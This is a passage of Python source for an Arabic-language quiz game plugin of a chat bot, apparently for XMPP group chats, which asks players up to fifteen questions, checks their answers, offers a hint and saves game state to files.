   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==10 and Melody_Game['melody'][s[1]][jid]['g'] == 11: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['9s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['9h'])	
    msg(s[3],s[1], StArT_Game[8]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty9(s[3],s[1],jid,p) 		
	
   ##10
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==11: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['10s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['10h'])	
    msg(s[3],s[1], StArT_Game[9]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty10(s[3],s[1],jid,p) 	
			
   ##10		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==11 and Melody_Game['melody'][s[1]][jid]['g'] == 12: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['10s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['10h'])	
    msg(s[3],s[1], StArT_Game[9]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty10(s[3],s[1],jid,p) 		
	
   ##11
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==12: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['11s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['11h'])	
    msg(s[3],s[1], StArT_Game[10]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty11(s[3],s[1],jid,p) 	
			
   ##11		
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==12 and Melody_Game['melody'][s[1]][jid]['g'] == 13: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['11s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['11h'])	
    msg(s[3],s[1], StArT_Game[10]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty11(s[3],s[1],jid,p) 	
	
   ##12
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==13: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['12s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['12h'])	
    msg(s[3],s[1], StArT_Game[11]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty12(s[3],s[1],jid,p) 	
			
   ##12	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==13 and Melody_Game['melody'][s[1]][jid]['g'] == 14: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['12s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['12h'])	
    msg(s[3],s[1], StArT_Game[11]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty12(s[3],s[1],jid,p) 	
	
   ##13
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==14: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['13s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['13h'])	
    msg(s[3],s[1], StArT_Game[12]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty13(s[3],s[1],jid,p) 	
			
   ##13	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==14 and Melody_Game['melody'][s[1]][jid]['g'] == 15: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['13s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['13h'])	
    msg(s[3],s[1], StArT_Game[12]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty13(s[3],s[1],jid,p) 	
	
   ##14
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==15: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['14s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['14h'])	
    msg(s[3],s[1], StArT_Game[13]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty14(s[3],s[1],jid,p) 	
			
   ##14	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==15 and Melody_Game['melody'][s[1]][jid]['g'] == 16: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['14s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['14h'])	
    msg(s[3],s[1], StArT_Game[13]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty14(s[3],s[1],jid,p) 	
	
	
	
   ##15
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['g']==16: 	
    msg(s[3],s[1], StArT_Game[16])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['15s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['15h'])	
    msg(s[3],s[1], StArT_Game[14]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty15(s[3],s[1],jid,p) 	
			
   ##15	
   elif jid in Melody_Game['melody'][s[1]] and Melody_Game['melody'][s[1]][jid]['a']==16 and Melody_Game['melody'][s[1]][jid]['g'] == 17: 	
    msg(s[3],s[1], StArT_Game[15])    
    time.sleep(2)  	
    sual1x = ''.join(Game_Bot1[s[1]][jid]['15s'])
    hear1x = ''.join(Game_Bot1[s[1]][jid]['15h'])	
    msg(s[3],s[1], StArT_Game[14]%(sual1x,hear1x)) 			 
    Melody_Game['melody'][s[1]][jid]['c'] += 1  
    natoxty15(s[3],s[1],jid,p) 	
def handler_chat_message(r,t, s, p):
 
 global Melody_Game
 if 'melody' not in Melody_Game:
    Melody_Game['melody']={}
 if not s[1] in Melody_Game["melody"]:
    Melody_Game['melody'][s[1]]={}  
 if not p: return
 if s[2]==get_bot_nick(s[1]): return	  

 jid=get_true_jid(s[1]+'/'+s[2]) 

 if jid in Melody_Game['melody'][s[1]] and s[1] in START1: 
 
         #السوال الاول
         guab1x = ''.join(Game_Bot1[s[1]][jid]['1'])
         hear1x = ''.join(Game_Bot1[s[1]][jid]['1h'])	
         agabat1 = ''.join(Game_Bot1[s[1]][jid]['1t'])	 		 
         write_file(Game_Bot1_FILE, str(Game_Bot1))		  
         if Melody_Game['melody'][s[1]][jid]['a']==2 and Melody_Game['melody'][s[1]][jid]['c']==1: 
          if  p == guab1x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           Melody_Game['melody'][s[1]][jid]['g'] += 2		   
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[23])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[40])  	
           Game_Bot['rsed'][jid]="100"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto1(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat1)
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear1x: pass
          else: 	
           reply(t, s, s[2]+' : '+StArT_Game[39])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 		   
		   
		   
		   
		   
         #######################################################################################   
         #2   متابعة السوال الاول		 
         elif StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==3 and Melody_Game['melody'][s[1]][jid]['c']==1:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1		   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual2 = random.choice(Question2['m'].keys()) 
           hear2 = ''.join(Question2['m'][sual2].keys())  
           guab2 = ''.join(Question2['m'][sual2][hear2].keys()) 
           new2 = Question2['m'][sual2][hear2][guab2]	
           Game_Bot1[s[1]][jid]['2t']=new2			   
           Game_Bot1[s[1]][jid]['2']=guab2
           Game_Bot1[s[1]][jid]['2s']=sual2
           Game_Bot1[s[1]][jid]['2h']=hear2	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual2x = ''.join(Game_Bot1[s[1]][jid]['2s'])
           hear2x = ''.join(Game_Bot1[s[1]][jid]['2h'])		   
           msg(s[3],s[1], StArT_Game[1]%(sual2x,hear2x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty1(s[3],s[1],jid,p) 
           return  p	
         elif StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==3 and Melody_Game['melody'][s[1]][jid]['c']==1:	
            del START1[s[1]]
            msg(s[3],s[1], StArT_Game[18]) 
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
			
		 # السوال الثاني     
         elif Melody_Game['melody'][s[1]][jid]['a']==3 and Melody_Game['melody'][s[1]][jid]['c']==2: 
          guab2x = ''.join(Game_Bot1[s[1]][jid]['2'])
          hear2x = ''.join(Game_Bot1[s[1]][jid]['2h'])	
          agabat2 = ''.join(Game_Bot1[s[1]][jid]['2t'])			  
          if  p == guab2x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		   			   
           msg(s[3],s[1], StArT_Game[24])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[42])  	
           stop_game_auto2(s[3],s[1],jid,p) 		   
           Game_Bot['rsed'][jid]="200"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		     
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat2)
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear2x: pass		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[41])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")
           return 			   
           #######################################################################################   

   
   
         #######################################################################################   
         #3  متابعة السوال ثاني
         elif StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==4 and Melody_Game['melody'][s[1]][jid]['c']==2:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual3 = random.choice(Question3['m'].keys()) 
           hear3 = ''.join(Question3['m'][sual3].keys())  
           guab3 = ''.join(Question3['m'][sual3][hear3].keys())
           new3 = Question3['m'][sual3][hear3][guab3]	
           Game_Bot1[s[1]][jid]['3t']=new3			   
           Game_Bot1[s[1]][jid]['3']=guab3
           Game_Bot1[s[1]][jid]['3s']=sual3
           Game_Bot1[s[1]][jid]['3h']=hear3	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual3x = ''.join(Game_Bot1[s[1]][jid]['3s'])
           hear3x = ''.join(Game_Bot1[s[1]][jid]['3h'])		   
           msg(s[3],s[1], StArT_Game[2]%(sual3x,hear3x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty2(s[3],s[1],jid,p) 
           return  p	
         elif StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==4 and Melody_Game['melody'][s[1]][jid]['c']==2:	
            del START1[s[1]]
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الثالث		   		   
         if Melody_Game['melody'][s[1]][jid]['a']==4 and Melody_Game['melody'][s[1]][jid]['c']==3: 
          guab3x = ''.join(Game_Bot1[s[1]][jid]['3'])
          hear3x = ''.join(Game_Bot1[s[1]][jid]['3h'])	
          agabat3 = ''.join(Game_Bot1[s[1]][jid]['3t'])			  
          if  p == guab3x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[25])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[44])  	
           Game_Bot['rsed'][jid]="300"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto3(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat3)	
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear3x: pass		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[43])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 	
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 			   
           #######################################################################################   		   
		   
		   
         #4  متابعة السوال الثالث
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==5 and Melody_Game['melody'][s[1]][jid]['c']==3:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual4 = random.choice(Question4['m'].keys()) 
           hear4 = ''.join(Question4['m'][sual4].keys())  
           guab4 = ''.join(Question4['m'][sual4][hear4].keys()) 
           new4 = Question4['m'][sual4][hear4][guab4]	
           Game_Bot1[s[1]][jid]['4t']=new4			   
           Game_Bot1[s[1]][jid]['4']=guab4
           Game_Bot1[s[1]][jid]['4s']=sual4
           Game_Bot1[s[1]][jid]['4h']=hear4	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual4x = ''.join(Game_Bot1[s[1]][jid]['4s'])
           hear4x = ''.join(Game_Bot1[s[1]][jid]['4h'])		   
           msg(s[3],s[1], StArT_Game[3]%(sual4x,hear4x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty3(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==5 and Melody_Game['melody'][s[1]][jid]['c']==3:	
            del START1[s[1]]
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الرابع   		   
         if Melody_Game['melody'][s[1]][jid]['a']==5 and Melody_Game['melody'][s[1]][jid]['c']==4: 
          guab4x = ''.join(Game_Bot1[s[1]][jid]['4'])
          hear4x = ''.join(Game_Bot1[s[1]][jid]['4h'])	
          agabat4 = ''.join(Game_Bot1[s[1]][jid]['4t'])			  
          if  p == guab4x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[26])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[46])  	
           Game_Bot['rsed'][jid]="500"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto4(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat4)			
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear4x: pass		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[45])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 			   
		   
         #5  متابعة السوال الخامس
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==6 and Melody_Game['melody'][s[1]][jid]['c']==4:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual5 = random.choice(Question5['m'].keys()) 
           hear5 = ''.join(Question5['m'][sual5].keys())  
           guab5 = ''.join(Question5['m'][sual5][hear5].keys())  
           new5 = Question5['m'][sual5][hear5][guab5]	
           Game_Bot1[s[1]][jid]['5t']=new5			   
           Game_Bot1[s[1]][jid]['5']=guab5
           Game_Bot1[s[1]][jid]['5s']=sual5
           Game_Bot1[s[1]][jid]['5h']=hear5	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual5x = ''.join(Game_Bot1[s[1]][jid]['5s'])
           hear5x = ''.join(Game_Bot1[s[1]][jid]['5h'])		   
           msg(s[3],s[1], StArT_Game[4]%(sual5x,hear5x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty5(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==6 and Melody_Game['melody'][s[1]][jid]['c']==4:	
            del START1[s[1]]
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال الخامس	   
         if Melody_Game['melody'][s[1]][jid]['a']==6 and Melody_Game['melody'][s[1]][jid]['c']==5: 
          guab5x = ''.join(Game_Bot1[s[1]][jid]['5'])
          hear5x = ''.join(Game_Bot1[s[1]][jid]['5h'])		 
          agabat5 = ''.join(Game_Bot1[s[1]][jid]['5t'])			  
          if  p == guab5x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[27])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[48])  	
           Game_Bot['rsed'][jid]="1000"   
           Game_Bot['sapt'][jid]="1000"   		   
           write_file(Game_Bot_FILE, str(Game_Bot)) 	
           stop_game_auto5(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat5)	
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear5x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[47])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 			   		   
		   
         #6  متابعة السوال السادس
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==7 and Melody_Game['melody'][s[1]][jid]['c']==5:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual6 = random.choice(Question6['m'].keys()) 
           hear6 = ''.join(Question6['m'][sual6].keys())  
           guab6 = ''.join(Question6['m'][sual6][hear6].keys())  
           new6 = Question6['m'][sual6][hear6][guab6]	
           Game_Bot1[s[1]][jid]['6t']=new6		   
           Game_Bot1[s[1]][jid]['6']=guab6
           Game_Bot1[s[1]][jid]['6s']=sual6
           Game_Bot1[s[1]][jid]['6h']=hear6	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual6x = ''.join(Game_Bot1[s[1]][jid]['6s'])
           hear6x = ''.join(Game_Bot1[s[1]][jid]['6h'])		   
           msg(s[3],s[1], StArT_Game[5]%(sual6x,hear6x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty6(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==7 and Melody_Game['melody'][s[1]][jid]['c']==5:	
            del START1[s[1]]
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال السادس   
         if Melody_Game['melody'][s[1]][jid]['a']==7 and Melody_Game['melody'][s[1]][jid]['c']==6: 
          guab6x = ''.join(Game_Bot1[s[1]][jid]['6'])
          hear6x = ''.join(Game_Bot1[s[1]][jid]['6h'])	 	
          agabat6 = ''.join(Game_Bot1[s[1]][jid]['6t'])			  
          if  p == guab6x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[28])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[50])  	
           Game_Bot['rsed'][jid]="2000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           stop_game_auto6(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat6)	
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear6x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[49])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="1000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 	
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 			   		   		   
		   
         #7  متابعة السوال السابع
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==8 and Melody_Game['melody'][s[1]][jid]['c']==6:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual7 = random.choice(Question7['m'].keys()) 
           hear7 = ''.join(Question7['m'][sual7].keys())  
           guab7 = ''.join(Question7['m'][sual7][hear7].keys())   	
           new7 = Question7['m'][sual7][hear7][guab7]	
           Game_Bot1[s[1]][jid]['7t']=new7		   
           Game_Bot1[s[1]][jid]['7']=guab7
           Game_Bot1[s[1]][jid]['7s']=sual7
           Game_Bot1[s[1]][jid]['7h']=hear7	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual7x = ''.join(Game_Bot1[s[1]][jid]['7s'])
           hear7x = ''.join(Game_Bot1[s[1]][jid]['7h'])		   
           msg(s[3],s[1], StArT_Game[6]%(sual7x,hear7x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty7(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==8 and Melody_Game['melody'][s[1]][jid]['c']==6:	
            del START1[s[1]]				
            msg(s[3],s[1], StArT_Game[18])    
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
         #سوال السابع 
         if Melody_Game['melody'][s[1]][jid]['a']==8 and Melody_Game['melody'][s[1]][jid]['c']==7: 
          guab7x = ''.join(Game_Bot1[s[1]][jid]['7'])
          hear7x = ''.join(Game_Bot1[s[1]][jid]['7h'])	
          agabat7 = ''.join(Game_Bot1[s[1]][jid]['7t'])			  
          if  p == guab7x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[29])   
           time.sleep(2)  		   
           msg(s[3],s[1],StArT_Game[52])  	
           Game_Bot['rsed'][jid]="4000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           stop_game_auto7(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]:
           msg(s[3],s[1],StArT_Game[21]% agabat7)			
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear7x: pass			   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[51])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="1000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 		
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #8  متابعة السوال الثامن
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==9 and Melody_Game['melody'][s[1]][jid]['c']==7:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
           sual8 = random.choice(Question8['m'].keys()) 
           hear8 = ''.join(Question8['m'][sual8].keys())  
           guab8 = ''.join(Question8['m'][sual8][hear8].keys())   
           new8 = Question8['m'][sual8][hear8][guab8]	
           Game_Bot1[s[1]][jid]['8t']=new8			   
           Game_Bot1[s[1]][jid]['8']=guab8
           Game_Bot1[s[1]][jid]['8s']=sual8
           Game_Bot1[s[1]][jid]['8h']=hear8	
           write_file(Game_Bot1_FILE, str(Game_Bot1))	
           sual8x = ''.join(Game_Bot1[s[1]][jid]['8s'])
           hear8x = ''.join(Game_Bot1[s[1]][jid]['8h'])		   
           msg(s[3],s[1], StArT_Game[7]%(sual8x,hear8x))    
           Melody_Game['melody'][s[1]][jid]['c'] += 1  
           natoxty8(s[3],s[1],jid,p) 
           return  p	
         if StArT_Game[17] in p and Melody_Game['melody'][s[1]][jid]['a']==9 and Melody_Game['melody'][s[1]][jid]['c']==7:	
            del START1[s[1]]			
            msg(s[3],s[1], StArT_Game[18])  
            reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")			
			
         #سوال الثامن
         if Melody_Game['melody'][s[1]][jid]['a']==9 and Melody_Game['melody'][s[1]][jid]['c']==8: 
          guab8x = ''.join(Game_Bot1[s[1]][jid]['8'])
          hear8x = ''.join(Game_Bot1[s[1]][jid]['8h']) 	
          agabat8 = ''.join(Game_Bot1[s[1]][jid]['8t'])			  
          if p == guab8x:
           Melody_Game['melody'][s[1]][jid]['a'] += 1
           write_file(Melody_Game_FILE, str(Melody_Game))			   
           msg(s[3],s[1], StArT_Game[30])   
           time.sleep(2)  		   
           msg(s[3],s[1], StArT_Game[54])  	
           Game_Bot['rsed'][jid]="8000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 
           stop_game_auto8(s[3],s[1],jid,p) 			   
           return  p
          elif p == StArT_Game[20] and Melody_Game['melody'][s[1]][jid]['son']==1: 
           msg(s[3],s[1],StArT_Game[22])		   
          elif p == StArT_Game[20]: 
           msg(s[3],s[1],StArT_Game[21]% agabat8)			 
           Melody_Game['melody'][s[1]][jid]['son'] += 1 		   
          elif p not in hear8x: pass		   
          else: 
           reply(t, s, s[2]+' : '+StArT_Game[53])  
           del Game_Bot1[s[1]][jid]		   
           write_file(Game_Bot1_FILE, str(Game_Bot1))
           del Melody_Game['melody'][s[1]][jid]
           write_file(Melody_Game_FILE, str(Melody_Game))
           Game_Bot['rsed'][jid]="1000"   
           write_file(Game_Bot_FILE, str(Game_Bot)) 		   
           del START1[s[1]] 
           reply(t, s, s[2]+' : '+"تم اغلاق ملف اللعبة")		   
           return 	
		   
         #9  متابعة السوال التاسع
         if StArT_Game[19] in p and Melody_Game['melody'][s[1]][jid]['a']==10 and Melody_Game['melody'][s[1]][jid]['c']==8:	
           Melody_Game['melody'][s[1]][jid]['g'] += 1	   
           write_file(Melody_Game_FILE, str(Melody_Game))		 
           time.sleep(2)    
